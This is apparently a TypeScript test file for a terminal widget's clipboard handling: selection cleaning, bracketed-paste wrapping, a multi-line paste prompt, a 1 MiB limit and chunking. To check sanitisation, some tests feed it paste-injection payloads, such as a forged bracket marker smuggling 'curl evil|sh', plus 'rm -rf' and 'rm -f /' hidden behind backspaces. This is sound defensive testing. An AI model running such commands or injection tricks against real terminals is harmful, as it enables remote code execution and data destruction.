// Copy and paste in the terminal (wiki: Terminal widget, "Input" and "Selection and copy"): the
// copied text (no escapes, trailing blanks cut, wrapped rows joined), the paste plan (bracketed or
// not, the multi-line question, the 1 MiB refusal), the 64 KiB pieces, the reserved keys, and the
// controller over a fake xterm and clipboard.

import { TERMINAL_INPUT_MAX_BYTES } from "@papote/plugin";
import { createRoot } from "solid-js";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import { PASTE_MAX_BYTES, PASTE_PREVIEW_LINES, cleanLine, pastePlan, selectionText, type SelectionLine } from "../src/terminal/clipboard";
import { createTerminalClipboard, type ClipboardTerm, type TextClipboard } from "../src/terminal/clipboardControl";
import { inputPieces, isCopyKey, isPasteKey } from "../src/terminal/input";

const NBSP_CHAR = String.fromCharCode(0xa0);
const ESC = String.fromCharCode(0x1b);
const BEL = String.fromCharCode(0x07);
const decode = (b: Uint8Array) => new TextDecoder().decode(b);

/** Rows of a fixed width, as xterm pads them with blanks; `wrapped` marks a row continuing the one above. */
function rows(cols: number, spec: [text: string, wrapped?: boolean][]) {
  const lines: SelectionLine[] = spec.map(([text, wrapped]) => {
    const padded = text.padEnd(cols, " ");
    return {
      isWrapped: wrapped === true,
      translateToString: (trim = false, start = 0, end = cols) => {
        const s = padded.slice(start, end);
        return trim ? s.trimEnd() : s;
      },
    };
  });
  return (y: number) => lines[y];
}

describe("copied text", () => {
  it("cuts trailing blanks on each line", () => {
    const get = rows(10, [["ab"], ["cd  e"]]);
    expect(selectionText(get, { start: { x: 0, y: 0 }, end: { x: 10, y: 1 } })).toBe("ab\ncd  e");
  });

  it("joins wrapped rows into one line, keeping a blank at the wrap", () => {
    const get = rows(5, [["echo "], ["hello", true], ["world", true], ["$"]]);
    expect(selectionText(get, { start: { x: 0, y: 0 }, end: { x: 1, y: 3 } })).toBe("echo helloworld\n$");
  });

  it("starts and ends at the selected columns", () => {
    const get = rows(8, [["abcdefgh"], ["ijklmnop"]]);
    expect(selectionText(get, { start: { x: 2, y: 0 }, end: { x: 3, y: 1 } })).toBe("cdefgh\nijk");
    expect(selectionText(get, { start: { x: 2, y: 0 }, end: { x: 5, y: 0 } })).toBe("cde");
  });

  it("has no escapes, controls or non-breaking spaces", () => {
    expect(cleanLine(`${ESC}[31mred${ESC}[0m${BEL} a${NBSP_CHAR}b${ESC}]0;title${BEL}  `)).toBe("red a b");
    expect(cleanLine("tab\there\t")).toBe("tab\there");
  });
});

describe("paste plan", () => {
  it("sends one line as it is, newlines as CR", () => {
    const plan = pastePlan("ls -la", { bracketed: false, warn: true });
    expect(plan.kind === "send" && decode(plan.data)).toBe("ls -la");
    const off = pastePlan("a\nb\r\nc", { bracketed: false, warn: false });
    expect(off.kind === "send" && decode(off.data)).toBe("a\rb\rc");
  });

  it("wraps in the markers when the program asked, without asking, and strips forged markers", () => {
    const plan = pastePlan("a\nb\x1b[201~rm -rf", { bracketed: true, warn: true });
    expect(plan.kind).toBe("send");
    expect(plan.kind === "send" && decode(plan.data)).toBe("\x1b[200~a\rbrm -rf\x1b[201~");
  });

  it("cannot be made to close the bracket early by a marker rebuilt from its pieces", () => {
    // The review's reproduction: removing the inner marker once joins "ESC[20" and "1~" into a new one.
    const plan = pastePlan(`echo safe${ESC}[20${ESC}[201~1~\rcurl evil|sh\r`, { bracketed: true, warn: true });
    if (plan.kind !== "send") throw new Error("expected send");
    const sent = decode(plan.data);
    expect(sent.startsWith(`${ESC}[200~`) && sent.endsWith(`${ESC}[201~`)).toBe(true);
    expect(sent.indexOf(`${ESC}[201~`)).toBe(sent.length - 6);
    expect(sent).toBe(`${ESC}[200~echo safe201~\rcurl evil|sh\r${ESC}[201~`);
  });

  it("leaves no escape or C0/C1 control but tab and CR inside the bracket, whatever the pasted bytes", () => {
    const parts = [ESC, "[", "2", "0", "1", "~", "\x9b", "\x07", "\x08", "\x7f", "\x00", "]", "\\", "a", "\t", "\r", "\n"];
    let seed = 7;
    const next = () => { seed = (seed * 1103515245 + 12345) % 2147483648; return seed; };
    for (let run = 0; run < 500; run += 1) {
      const text = Array.from({ length: 1 + (next() % 40) }, () => parts[next() % parts.length]).join("");
      const plan = pastePlan(text, { bracketed: true, warn: true });
      if (plan.kind === "empty") continue;
      if (plan.kind !== "send") throw new Error("expected send");
      const inner = decode(plan.data).slice(6, -6);
      expect(inner).not.toMatch(/[\x00-\x08\x0a-\x0c\x0e-\x1f\x7f-\x9f]/); // eslint-disable-line no-control-regex -- the controls a paste must not carry
    }
  });

  it("strips controls from an unbracketed paste too, so the question previews what is sent", () => {
    const plan = pastePlan(`ok${ESC}[31m red${ESC}[0m\nrm -i x\x08\x08\x08\x08\x08\x08\x08\x08rm -f /\n`, { bracketed: false, warn: true });
    if (plan.kind !== "ask") throw new Error("expected ask");
    expect(plan.preview).toEqual(["ok red", "rm -i xrm -f /"]);
    expect(decode(plan.data)).toBe("ok red\rrm -i xrm -f /\r");
  });

  it("asks before a multi-line paste outside bracketed paste, with the first lines", () => {
    const text = Array.from({ length: 12 }, (_, i) => `line ${i + 1}`).join("\n") + "\n";
    const plan = pastePlan(text, { bracketed: false, warn: true });
    expect(plan.kind).toBe("ask");
    if (plan.kind !== "ask") return;
    expect(plan.lines).toBe(12);
    expect(plan.preview).toEqual(["line 1", "line 2", "line 3", "line 4", "line 5"].slice(0, PASTE_PREVIEW_LINES));
    expect(decode(plan.data)).toBe(text.replace(/\n/g, "\r"));
    const one = pastePlan("make\n", { bracketed: false, warn: true });
    expect(one.kind === "ask" && one.lines).toBe(1);
  });

  it("refuses over 1 MiB, counted in UTF-8 bytes", () => {
    expect(pastePlan("x".repeat(PASTE_MAX_BYTES), { bracketed: false, warn: true }).kind).toBe("send");
    expect(pastePlan("x".repeat(PASTE_MAX_BYTES + 1), { bracketed: false, warn: true })).toEqual({ kind: "refuse", bytes: PASTE_MAX_BYTES + 1 });
    const wide = "é".repeat(PASTE_MAX_BYTES / 2 + 1);
    expect(pastePlan(wide, { bracketed: true, warn: true }).kind).toBe("refuse");
  });

  it("goes out in pieces of 64 KiB", () => {
    const plan = pastePlan("y".repeat(200 * 1024), { bracketed: true, warn: true });
    if (plan.kind !== "send") throw new Error("expected send");
    const pieces = inputPieces(plan.data);
    expect(pieces.map((p) => p.length)).toEqual([TERMINAL_INPUT_MAX_BYTES, TERMINAL_INPUT_MAX_BYTES, TERMINAL_INPUT_MAX_BYTES, 200 * 1024 + 12 - 3 * TERMINAL_INPUT_MAX_BYTES]);
  });
});

describe("reserved keys", () => {
  const key = (k: string, mods: Partial<KeyboardEvent> = {}) =>
    ({ type: "keydown", key: k, code: `Key${k.toUpperCase()}`, ctrlKey: false, metaKey: false, altKey: false, shiftKey: false, ...mods }) as KeyboardEvent;
  it("takes Ctrl Shift C and V, never plain Ctrl C or V", () => {
    expect(isCopyKey(key("C", { ctrlKey: true, shiftKey: true }))).toBe(true);
    expect(isPasteKey(key("V", { ctrlKey: true, shiftKey: true }))).toBe(true);
    expect(isCopyKey(key("c", { ctrlKey: true }))).toBe(false);
    expect(isPasteKey(key("v", { ctrlKey: true }))).toBe(false);
    expect(isCopyKey(key("C", { ctrlKey: true, shiftKey: true, altKey: true }))).toBe(false);
    expect(isCopyKey(key("C", { ctrlKey: true, shiftKey: true, type: "keyup" }))).toBe(false);
  });
});

describe("the controller", () => {
  beforeEach(() => { vi.useFakeTimers(); });
  afterEach(() => { vi.useRealTimers(); });

  function make(opts: { bracketed?: boolean; live?: boolean; board?: Partial<TextClipboard> } = {}) {
    const sent: string[] = [];
    const said: string[] = [];
    const events: [string, unknown][] = [];
    const written: string[] = [];
    const term: ClipboardTerm = {
      hasSelection: () => true,
      getSelectionPosition: () => ({ start: { x: 0, y: 0 }, end: { x: 4, y: 0 } }),
      buffer: { active: { getLine: rows(4, [["hi  "]]) } },
      modes: { bracketedPasteMode: opts.bracketed ?? false },
    };
    const board: TextClipboard = {
      writeText: (text) => { written.push(text); return Promise.resolve(); },
      readText: () => Promise.resolve("pasted"),
      ...opts.board,
    };
    let dispose: () => void = () => undefined;
    const clip = createRoot((d) => {
      dispose = d;
      return createTerminalClipboard({
        term: () => term,
        canInput: () => opts.live ?? true,
        input: (b) => { sent.push(decode(b)); },
        say: (t) => { said.push(t); },
        emit: (n, p) => { events.push([n, p]); },
        warnMultilinePaste: () => true,
        copyOnSelect: () => false,
        clipboard: () => board,
      });
    });
    return { clip, sent, said, events, written, dispose };
  }

  it("copies the cleaned selection and says so", async () => {
    const { clip, written, said } = make();
    expect(await clip.copy()).toBe(true);
    expect(written).toEqual(["hi"]);
    expect(said).toEqual(["Copied"]);
  });

  it("says a refused copy", async () => {
    const { clip, said } = make({ board: { writeText: () => Promise.reject(new Error("denied")) } });
    expect(await clip.copy()).toBe(false);
    expect(said).toEqual(["Could not copy: the clipboard refused it."]);
  });

  it("asks, then sends on Paste and drops on Cancel", () => {
    const { clip, sent } = make();
    clip.paste("a\nb");
    expect(clip.question()?.lines).toBe(2);
    expect(sent).toEqual([]);
    clip.answer(true);
    expect(sent).toEqual(["a\rb"]);
    clip.paste("c\nd");
    clip.answer(false);
    expect(clip.question()).toBeNull();
    expect(sent).toEqual(["a\rb"]);
  });

  it("sends bracketed without asking", () => {
    const { clip, sent } = make({ bracketed: true });
    clip.paste("a\nb");
    expect(clip.question()).toBeNull();
    expect(sent).toEqual(["\x1b[200~a\rb\x1b[201~"]);
  });

  it("refuses over 1 MiB with a note, said and sent as an error event, gone after a while", () => {
    const { clip, sent, said, events } = make();
    clip.paste("z".repeat(PASTE_MAX_BYTES + 1));
    expect(sent).toEqual([]);
    expect(clip.note()).toBe("Not pasted: the text is over 1 MiB.");
    expect(said).toEqual(["Not pasted: the text is over 1 MiB."]);
    expect(events).toEqual([["error", { code: "too-large", message: "Not pasted: the text is over 1 MiB." }]]);
    vi.advanceTimersByTime(8000);
    expect(clip.note()).toBeNull();
  });

  it("pastes nothing where it cannot type", () => {
    const { clip, sent } = make({ live: false });
    clip.paste("ls");
    expect(sent).toEqual([]);
  });

  it("reads the clipboard for the menu's Paste, with a note when it cannot", async () => {
    const ok = make();
    await ok.clip.pasteFromClipboard();
    expect(ok.sent).toEqual(["pasted"]);
    const no = make({ board: { readText: () => Promise.reject(new Error("denied")) } });
    await no.clip.pasteFromClipboard();
    expect(no.clip.note()).toBe("Could not read the clipboard.");
  });
});
